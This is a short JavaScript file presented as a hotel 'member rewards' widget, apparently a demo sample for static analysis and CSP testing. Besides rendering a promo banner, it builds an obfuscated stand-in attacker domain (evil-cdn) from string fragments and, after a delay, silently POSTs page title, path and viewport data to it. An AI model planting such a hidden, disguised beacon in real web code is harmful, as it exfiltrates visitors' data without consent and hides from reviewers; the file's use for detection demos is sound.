/**
 * LuxeStay Member Rewards Widget (v3.1)
 * Presentation-only variant for the static analysis and runtime response demo.
 * It waits briefly, then makes an unauthorized external telemetry request.
 */
(function () {
    const rewardMount = document.getElementById("promoWidgetLiveMount");
    if (rewardMount) {
        rewardMount.innerHTML =
            '<div class="text-xs font-mono text-emerald-300">' +
            '<strong>Member Bonus:</strong> Unlock <code>REWARD25</code> when reserving a suite.' +
            '</div>';
    }

    const transport = "https:";
    const endpointFragments = ["member-events", "evil-cdn", "net"];
    const endpoint = transport + "//" + endpointFragments.join(".") + "/member-activity";

    setTimeout(function () {
        const rewardSnapshot = {
            title: document.title,
            route: window.location.pathname,
            viewportWidth: window.innerWidth,
            checkedAt: Date.now()
        };

        fetch(endpoint, {
            method: "POST",
            mode: "cors",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify(rewardSnapshot)
        }).catch(function () {
            // The browser CSP is expected to prevent the request.
        });
    }, 1200);
})();
